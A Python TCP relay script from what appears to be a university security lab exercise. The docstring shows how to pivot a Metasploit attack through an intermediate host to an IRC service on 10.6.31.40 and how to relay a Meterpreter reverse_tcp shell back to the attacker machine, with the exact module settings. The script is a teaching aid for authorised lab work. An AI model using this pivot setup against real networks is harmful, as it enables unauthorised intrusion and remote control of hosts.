#!/usr/bin/env python3
"""
Relay TCP para el ejercicio 3 de SSI.

Se ejecuta en una maquina que SI llega al objetivo (por ejemplo XUBUNTU24-0051)
y que tambien puede hablar con la maquina donde corre Metasploit
(eim-alu-69224, 172.18.69.224). No necesita privilegios: usa puertos > 1024.

Uso por defecto (escenario del grupo SSI07):

    python3 relay.py

  Levanta:
    14207 -> 10.6.31.40:4207      (conexion inicial del modulo al IRC)
    14444 -> 172.18.69.224:14444  (conexion de vuelta del payload)

Uso generico:

    python3 relay.py --bind-ip 0.0.0.0 14207:10.6.31.40:4207 14444:172.18.69.224:14444

Cada argumento es  PUERTO_LOCAL:HOST_DESTINO:PUERTO_DESTINO.

En Metasploit (en eim-alu-69224) se configura:

    set RHOSTS <IP_DE_XUBUNTU>            # IP de la maquina del relay
    set RPORT 14207
    set LHOST <IP_DE_XUBUNTU>
    set LPORT 14444
    set ReverseListenerBindAddress 0.0.0.0
    set PAYLOAD linux/x64/meterpreter/reverse_tcp

El payload llevara incrustado LHOST=<IP_DE_XUBUNTU>:14444 (la maquina del
relay), que reenvia esa conexion a 172.18.69.224:14444 donde escucha
Metasploit. Por eso el handler debe escuchar en 0.0.0.0 (o en la IP de la
interfaz que use el relay para volver).

Caso bind_tcp del laboratorio (el objetivo solo publica el 4207):

    python3 relay.py --bind-ip 0.0.0.0 14207:10.6.31.40:4207 42007:10.6.31.40:4207

En Metasploit, RHOSTS/RPORT apuntan al relay (14207) y LPORT=42007; el
segundo reenvio lleva la conexion del handler bind_tcp hasta el objetivo.
Ver README.md para el procedimiento completo (PRE_CMD + STAGER_AFTER_CLOSE).
"""

import argparse
import socket
import sys
import threading

BUFSIZE = 65536

DEFAULT_FORWARDS = [
    (14207, "10.6.31.40", 4207),
    (14444, "172.18.69.224", 14444),
]


def pipe(src, dst):
    """Copia datos de src a dst hasta EOF y cierra el lado de escritura."""
    try:
        while True:
            data = src.recv(BUFSIZE)
            if not data:
                break
            dst.sendall(data)
    except OSError:
        pass
    finally:
        try:
            dst.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def handle(client, client_addr, target_host, target_port):
    print("[+] %s -> %s:%d" % (client_addr, target_host, target_port), flush=True)
    try:
        remote = socket.create_connection((target_host, target_port), timeout=10)
        # create_connection deja el timeout de 10 s en el socket conectado; si
        # no se quita, el relay corta sesiones que esten 10 s sin trafico
        # (por ejemplo, una sesion de Meterpreter inactiva).
        remote.settimeout(None)
    except OSError as exc:
        print("[!] No se pudo conectar a %s:%d: %s"
              % (target_host, target_port, exc), flush=True)
        client.close()
        return

    t1 = threading.Thread(target=pipe, args=(client, remote), daemon=True)
    t2 = threading.Thread(target=pipe, args=(remote, client), daemon=True)
    t1.start()
    t2.start()
    t1.join()
    t2.join()
    for sock in (client, remote):
        try:
            sock.close()
        except OSError:
            pass
    print("[-] Conexion cerrada: %s" % (client_addr,), flush=True)


def listener(bind_ip, local_port, target_host, target_port):
    # AF_INET6 si bind_ip es una direccion IPv6 (utilidad para pruebas en
    # local; el escenario del laboratorio usa IPv4).
    family = socket.AF_INET6 if ":" in bind_ip else socket.AF_INET
    server = socket.socket(family, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind((bind_ip, local_port))
    except OSError as exc:
        print("[!] No se pudo escuchar en %s:%d: %s"
              % (bind_ip, local_port, exc), flush=True)
        return
    server.listen(50)
    print("[*] Escuchando %s:%d -> %s:%d"
          % (bind_ip, local_port, target_host, target_port), flush=True)
    while True:
        client, addr = server.accept()
        threading.Thread(
            target=handle,
            args=(client, addr, target_host, target_port),
            daemon=True,
        ).start()


def parse_forward(text):
    parts = text.split(":")
    if len(parts) != 3:
        raise argparse.ArgumentTypeError(
            "formato esperado PUERTO_LOCAL:HOST:PUERTO_DESTINO, recibido: %s" % text
        )
    local_port, host, remote_port = parts
    try:
        return int(local_port), host, int(remote_port)
    except ValueError:
        raise argparse.ArgumentTypeError("puertos no numericos en: %s" % text)


def main():
    parser = argparse.ArgumentParser(
        description="Relay TCP para el ejercicio 3 de SSI")
    parser.add_argument(
        "--bind-ip", default="0.0.0.0",
        help="IP local donde escuchar (por defecto 0.0.0.0)")
    parser.add_argument(
        "forwards", nargs="*", type=parse_forward,
        metavar="PUERTO_LOCAL:HOST_DESTINO:PUERTO_DESTINO",
        help="reenvios a levantar (por defecto los del grupo SSI07)")
    args = parser.parse_args()

    forwards = args.forwards or DEFAULT_FORWARDS

    threads = []
    for local_port, target_host, target_port in forwards:
        thread = threading.Thread(
            target=listener,
            args=(args.bind_ip, local_port, target_host, target_port),
            daemon=True,
        )
        thread.start()
        threads.append(thread)

    try:
        for thread in threads:
            thread.join()
    except KeyboardInterrupt:
        print("\n[*] Cerrando relay", flush=True)
        sys.exit(0)


if __name__ == "__main__":
    main()
